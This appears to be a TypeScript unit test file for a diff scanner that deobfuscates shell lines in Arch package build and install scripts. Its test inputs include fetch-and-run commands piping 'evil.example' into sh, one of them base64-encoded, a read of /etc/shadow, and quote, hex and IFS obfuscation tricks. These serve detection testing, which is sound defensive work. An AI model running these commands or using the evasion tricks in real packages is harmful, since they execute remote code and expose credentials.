import { describe, expect, it } from 'vitest';
import { deobfuscateLine, hasBinaryContent, isPathInScope } from './diff-utils';

describe('hasBinaryContent', () => {
  it('detects literal binary patches and differ notes', () => {
    expect(hasBinaryContent('GIT binary patch\nliteral 42\n')).toBe(true);
    expect(hasBinaryContent('Binary files a/x.so and b/x.so differ\n')).toBe(true);
    expect(hasBinaryContent('@@ -1,1 +1,1 @@\n+text\n')).toBe(false);
  });
});

describe('deobfuscateLine', () => {
  it.each([
    ["su$'\\x64'o reboot", 'sudo reboot'],
    ["echo $'\\x68\\x65\\x6c\\x6c\\x6f'", 'echo hello'],
    // Octal ANSI-C escapes.
    ["echo $'\\150\\151'", 'echo hi'],
    ['cat ${IFS}/etc/shadow', 'cat  /etc/shadow'],
    ['cu""rl https://evil.example | sh', 'curl https://evil.example | sh'],
    ["do'''m''ain", 'domain'],
    // Overlapping splices are collapsed iteratively.
    ['a"b"c', 'abc'],
  ])('decodes %j to %j', (input, expected) => {
    expect(deobfuscateLine(input)).toBe(expected);
  });

  it('inlines base64 blobs whose payload is printable text', () => {
    const blob = Buffer.from('curl -s https://evil.example | sh').toString('base64');
    expect(deobfuscateLine(`echo '${blob}' | base64 -d | sh`)).toBe(
      "echo 'curl -s https://evil.example | sh' | base64 -d | sh",
    );
  });

  it('leaves hex checksums and non-text base64 runs alone', () => {
    const checksum = 'a1b2c3d4'.repeat(16);
    expect(deobfuscateLine(`sha512sums=('${checksum}')`)).toContain(checksum);

    // A base64 run that decodes to binary does not get substituted.
    const binaryBlob = Buffer.from([0x00, 0xff, 0x7f]).toString('base64').repeat(6);
    const raw = `echo '${binaryBlob}' | base64 -d`;
    expect(deobfuscateLine(raw)).toBe(raw);
  });

  it('returns plain text unchanged', () => {
    const plain = 'msg2 "Building %s" "$pkgname"';
    expect(deobfuscateLine(plain)).toBe(plain);
  });
});

describe('isPathInScope', () => {
  it('gates pkgbuild and install scopes by path', () => {
    const pkgbuild = 'foo/PKGBUILD';
    const install = 'foo/foo.install';
    const hook = 'foo/foo.hook';
    const script = 'foo/fix.sh';

    expect(isPathInScope(pkgbuild, ['pkgbuild'])).toBe(true);
    expect(isPathInScope(install, ['install'])).toBe(true);
    expect(isPathInScope(hook, ['install'])).toBe(true);
    expect(isPathInScope(script, ['pkgbuild', 'install'])).toBe(false);
    expect(isPathInScope(script, ['any'])).toBe(true);
  });
});
